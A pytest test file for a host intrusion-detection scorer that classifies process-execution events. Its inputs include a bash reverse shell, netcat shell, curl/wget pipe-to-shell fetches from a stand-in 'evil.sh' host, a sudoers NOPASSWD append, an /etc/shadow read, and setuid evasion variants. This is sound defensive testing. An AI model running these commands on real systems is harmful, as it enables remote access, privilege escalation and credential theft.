import pytest

from node_scoring import score_event, RuleScorer


def _alerts(*argv):
    return score_event({"comm": argv[0], "args": list(argv)})["is_threat"]


def _ev(**kw):
    base = {"event_type": "execve", "comm": "", "exe": "", "args": []}
    base.update(kw)
    return base


def test_reverse_shell_is_critical():
    v = score_event(
        _ev(
            comm="bash",
            exe="/usr/bin/bash",
            args=["bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] == "critical"
    assert "/dev/tcp" in v["summary"]


def test_offensive_tool_flagged():
    v = score_event(_ev(comm="nc", exe="/usr/bin/nc", args=["nc", "-e", "/bin/sh"]))
    assert v["is_threat"] is True
    assert v["score"] >= 0.9


def test_exec_from_tmp_is_high():
    v = score_event(_ev(comm="x", exe="/tmp/x", args=["/tmp/x"]))
    assert v["is_threat"] is True
    assert v["severity"] == "high"


def test_benign_is_not_threat():
    v = score_event(_ev(comm="ls", exe="/usr/bin/ls", args=["ls", "-la"]))
    assert v["is_threat"] is False
    assert v["severity"] == "info"


def test_rulescorer_matches_function():
    ev = _ev(comm="nc", exe="/usr/bin/nc", args=["nc"])
    assert RuleScorer().score(ev) == score_event(ev)


# --- privilege escalation ----------------------------------------------------


def test_setuid_bit_added_is_high():
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "u+s", "/tmp/rootbash"])
    )
    assert v["is_threat"] is True
    assert v["severity"] == "high"
    assert "setuid" in v["summary"]


def test_setuid_numeric_mode_is_high():
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "4755", "/tmp/x"])
    )
    assert v["is_threat"] is True
    assert v["severity"] == "high"
    assert "setuid" in v["summary"]


def test_plain_chmod_mode_is_benign():
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "644", "/home/u/x.txt"])
    )
    assert v["is_threat"] is False


def test_capability_grant_via_setcap_is_high():
    v = score_event(
        _ev(
            comm="setcap",
            exe="/usr/sbin/setcap",
            args=["setcap", "cap_setuid+ep", "/tmp/x"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] == "high"
    assert "capabilit" in v["summary"]


def test_sudoers_write_is_critical():
    v = score_event(
        _ev(
            comm="bash",
            exe="/usr/bin/bash",
            args=["bash", "-c", "echo 'evil ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] == "critical"
    assert "sudoers" in v["summary"]


def test_known_privesc_binary_is_flagged():
    v = score_event(
        _ev(comm="pkexec", exe="/usr/bin/pkexec", args=["pkexec", "/bin/sh"])
    )
    assert v["is_threat"] is True
    assert "privilege-escalation" in v["summary"]


def test_shadow_file_read_is_high_credential_access():
    v = score_event(_ev(comm="cat", exe="/usr/bin/cat", args=["cat", "/etc/shadow"]))
    assert v["is_threat"] is True
    assert v["severity"] == "high"
    assert "credential" in v["summary"]


def test_add_to_privileged_group_is_high():
    v = score_event(
        _ev(
            comm="usermod",
            exe="/usr/sbin/usermod",
            args=["usermod", "-aG", "sudo", "evil"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] == "high"
    assert "privileged group" in v["summary"]


def test_add_to_ordinary_group_is_benign():
    v = score_event(
        _ev(
            comm="usermod",
            exe="/usr/sbin/usermod",
            args=["usermod", "-aG", "audio", "alice"],
        )
    )
    assert v["is_threat"] is False


def test_plain_sudo_is_not_a_threat():
    v = score_event(
        _ev(comm="sudo", exe="/usr/bin/sudo", args=["sudo", "apt", "update"])
    )
    assert v["is_threat"] is False


# --- suspicious execution patterns -------------------------------------------


def test_curl_pipe_shell_is_critical():
    v = score_event(
        _ev(
            comm="bash",
            exe="/usr/bin/bash",
            args=["bash", "-c", "curl -s http://evil.sh | bash"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] == "critical"
    assert "pipe" in v["summary"] or "download" in v["summary"]


def test_wget_pipe_shell_is_critical():
    v = score_event(
        _ev(comm="sh", exe="/bin/sh", args=["sh", "-c", "wget -qO- http://x/y.sh | sh"])
    )
    assert v["is_threat"] is True
    assert v["severity"] == "critical"


def test_base64_decode_pipe_shell_is_high():
    v = score_event(
        _ev(
            comm="bash",
            exe="/usr/bin/bash",
            args=["bash", "-c", "echo ZXZpbAo= | base64 -d | bash"],
        )
    )
    assert v["is_threat"] is True
    assert v["severity"] in ("high", "critical")
    assert "base64" in v["summary"]


def test_chmod_exec_in_world_writable_is_flagged():
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "+x", "/tmp/payload"])
    )
    assert v["is_threat"] is True
    assert "executable" in v["summary"]


def test_benign_curl_without_pipe_is_not_threat():
    v = score_event(
        _ev(comm="curl", exe="/usr/bin/curl", args=["curl", "-O", "http://x/file"])
    )
    assert v["is_threat"] is False


# --- numeric-mode and path-matching edge cases --------------------------------


def test_setuid_mode_with_sticky_bit_7755_is_flagged():
    # First octal digit 7 = setuid+setgid+sticky — every digit 2-7 carries
    # setuid and/or setgid and must be detected, not just 2/4/6.
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "7755", "/usr/bin/x"])
    )
    assert v["is_threat"] is True
    assert "setuid" in v["summary"]


def test_year_like_number_inside_path_is_not_setuid():
    # "2026" is part of a path token, not a standalone mode argument.
    v = score_event(
        _ev(
            comm="chmod",
            exe="/usr/bin/chmod",
            args=["chmod", "u+w", "/backup/2026/report"],
        )
    )
    assert v["is_threat"] is False


def test_chmod_600_in_tmp_is_not_an_exec_grant():
    # Mode 600 (octal) grants no execute bit; decimal parsing would misflag it.
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "600", "/tmp/secret"])
    )
    assert v["is_threat"] is False


def test_chmod_444_in_tmp_is_not_an_exec_grant():
    # Mode 444 (octal) is read-only for everyone.
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "444", "/tmp/notes"])
    )
    assert v["is_threat"] is False


def test_chmod_755_in_tmp_is_flagged_executable():
    # Guard pin: a real octal exec grant on a world-writable path stays flagged.
    v = score_event(
        _ev(comm="chmod", exe="/usr/bin/chmod", args=["chmod", "755", "/tmp/drop.sh"])
    )
    assert v["is_threat"] is True
    assert "executable" in v["summary"]


def test_path_merely_containing_tmp_substring_is_not_world_writable():
    # /home/user/tmpfile contains "/tmp" as a substring but is not under /tmp/.
    v = score_event(
        _ev(
            comm="chmod",
            exe="/usr/bin/chmod",
            args=["chmod", "+x", "/home/user/tmpfile"],
        )
    )
    assert v["is_threat"] is False


def test_private_temp_directory_is_not_an_alert():
    """apt runs exactly this on every update."""
    event = {"comm": "chmod", "args": ["chmod", "700", "/tmp/apt-key-gpghome.Ab12"]}
    assert not score_event(event)["is_threat"]
    shared = {"comm": "chmod", "args": ["chmod", "755", "/tmp/payload"]}
    assert score_event(shared)["is_threat"]


def test_interactive_flag_must_belong_to_the_shell():
    def alerts(*argv):
        return score_event({"comm": argv[0], "args": list(argv)})["is_threat"]

    assert alerts("bash", "-i")
    assert alerts("bash", "-li")
    assert alerts("sh", "-ic", "id")
    assert alerts("bash", "--rcfile", "/dev/shm/r", "-i")
    assert alerts("bash", "--norc", "-o", "vi", "-i")
    assert alerts("bash", "+e", "-i")
    assert not alerts("sh", "-c", "grep -i error /srv/log")
    assert not alerts("sh", "-c", "lsb_release -is 2>/dev/null")
    assert not alerts("bash", "deploy.sh", "-i")
    assert not alerts("bash", "-eo", "pipefail", "-c", "sort -i x")


def test_script_launched_from_temp_path_is_flagged():
    """auditd reports the interpreter as exe, so exe alone misses scripts."""

    def launch(comm, *argv):
        return score_event({"comm": comm, "exe": "/usr/bin/dash", "args": list(argv)})

    assert launch("x", "/bin/sh", "/tmp/x")["is_threat"]
    assert launch("x", "/bin/sh", "-e", "/tmp/x", "arg")["is_threat"]
    assert not launch("backup", "/bin/sh", "/usr/local/bin/backup")["is_threat"]
    assert not launch("sh", "sh", "/tmp/x")["is_threat"]


@pytest.mark.parametrize(
    "mode",
    [
        "u+s",
        "+s",
        "ug+s",
        "a+s",
        "u=rwxs",
        "g-w,u+s",
        "4755",
        "04755",
        "6755",
        "7755",
        "u+xs",
        "-x,u+s",
        "u+x+s",
        "+4000",
        "=4755",
        "u+rz+s",
    ],
)
def test_setuid_is_an_alert_however_it_is_spelled(mode):
    assert _alerts("chmod", mode, "/srv/tool")
    assert _alerts("chmod", "-R", mode, "/srv/tool")
    assert _alerts("install", "-m", mode, "a", "/srv/tool")


@pytest.mark.parametrize(
    "mode", ["2770", "2750", "g+s", "02775", "u-s", "g-s,o-x", "755", "+x"]
)
def test_shared_directories_and_removed_bits_are_not(mode):
    """Packages make setgid directories routinely, for example /etc/redis."""
    assert not _alerts("chmod", mode, "/etc/redis")


def test_file_names_are_not_mistaken_for_modes():
    assert not _alerts("chmod", "644", "notes.txt", "release-s", "my=files", "2026")
    assert not _alerts("chmod", "644", "a-very-long-file-name-" * 5 + ".txt")
    assert not _alerts("install", "-m", "644", "sm4755.conf", "/etc/app/")


@pytest.mark.parametrize(
    "argv",
    [
        ("chmod", "-x", "u+s", "/srv/tool"),
        ("chmod", "--", "u+s", "/srv/tool"),
        ("chmod", "--reference=/usr/bin/su", "/srv/tool"),
        ("chmod", "--ref", "/usr/bin/su", "/srv/tool"),
        ("install", "--owner", "root", "-m", "4755", "a", "/srv/tool"),
        ("install", "-t", "/srv/d", "-Dm4755", "a"),
        ("install", "-gd", "-m", "2755", "a", "/srv/tool"),
        ("install", "-S", "-d", "-m", "2755", "a", "/srv/tool"),
        ("install", "-m", "2755", "--", "-d", "/srv/tool"),
        ("chmod", "u+" + "s" * 200, "/srv/tool"),
        ("chmod", "u=" + "s" * 200, "/srv/tool"),
        ("chmod", "0" * 70 + "4755", "/srv/tool"),
        ("install", "-m", "0" * 70 + "4755", "a", "/srv/tool"),
        ("install", "-Dm" + "0" * 70 + "4755", "a", "/srv/tool"),
        ("install", "--mode=" + "0" * 70 + "4755", "a", "/srv/tool"),
        ("install", "--mod=" + "0" * 70 + "4755", "a", "/srv/tool"),
        ("install", "--mod=u+" + "s" * 90, "a", "/srv/tool"),
        ("install", "-Tm" + "0" * 70 + "4755", "a", "/srv/tool"),
        ("install", "-" + "v" * 70 + "m4755", "a", "/srv/tool"),
        ("install", "-m", "--x,u+s", "a", "/srv/tool"),
        ("chmod", "--", "--x,u+s", "/srv/tool"),
        ("install", "-Zm" + "0" * 70 + "4755", "a", "/srv/tool"),
    ],
)
def test_option_tricks_do_not_hide_a_mode(argv):
    assert _alerts(*argv)


@pytest.mark.parametrize(
    "option", ["-Dm4755", "-m4755", "--mode=4755", "--mod=4755", "-bm4755"]
)
def test_install_modes_are_read_as_install_reads_them(option):
    assert _alerts("install", option, "a", "/srv/tool")
    assert _alerts("install", "-o", "root", "-Dm", "4755", "a", "/srv/tool")


@pytest.mark.parametrize(
    "argv",
    [
        ("chmod", "2755", "/usr/local/bin/tool"),
        ("chmod", "g+s", "/home/dev/tool"),
        ("chmod", "g+s", "/tmp/tool"),
        ("install", "-m", "2755", "a", "/srv/tool"),
    ],
)
def test_setgid_on_a_program_is_an_alert(argv):
    assert _alerts(*argv)


def test_setgid_directories_made_by_install_are_not():
    assert not _alerts("install", "-d", "-m", "2770", "/etc/redis")


@pytest.mark.parametrize("unit", ["m", "+", "=s-", "u+", "7", "-m", "s,"])
def test_hostile_words_are_cheap_to_check(unit):
    import time

    started = time.monotonic()
    for comm in ("chmod", "install"):
        _alerts(comm, (unit * 130_000)[:130_000], *[unit * 20] * 500)
    assert time.monotonic() - started < 2


# As recorded on Ubuntu 24.04, whose dmesg.service has savelog run it at every boot.
_BOOT_LOG_ROTATION = {
    "comm": "chmod",
    "exe": "/usr/bin/chmod",
    "args": ["chmod", "--reference=/var/log/dmesg", "--", "/var/log/dmesg.new"],
    "args_partial": False,
    "cwd": "/",
    "uid": 0,
    "ses": None,
}


def test_ubuntu_rotating_its_boot_log_is_not_an_alert():
    assert not score_event(_ev(**_BOOT_LOG_ROTATION))["is_threat"]


@pytest.mark.parametrize(
    "difference",
    [
        {"args": ["chmod", "--reference=/usr/bin/su", "--", "/var/log/dmesg.new"]},
        {"args": ["chmod", "--reference=/var/log/dmesg", "--", "/srv/tool"]},
        # Either name could be a link to a program.
        {"args": ["chmod", "--reference=/var/log/a", "--", "/var/log/a.new"]},
        {"args": [*_BOOT_LOG_ROTATION["args"], "/srv/tool"]},
        {"args_partial": True},
        {"exe": "/tmp/chmod"},
        {"cwd": "/var/log"},
        {"uid": 1000},
        {"uid": None},
        {"ses": 3},
    ],
)
def test_anything_else_that_copies_a_mode_is(difference):
    assert score_event(_ev(**{**_BOOT_LOG_ROTATION, **difference}))["is_threat"]


def test_values_of_other_long_options_are_not_modes():
    assert not _alerts(
        "install", "--owner=syslog", "--suffix=.s", "-m", "644", "a", "/etc/app/b"
    )
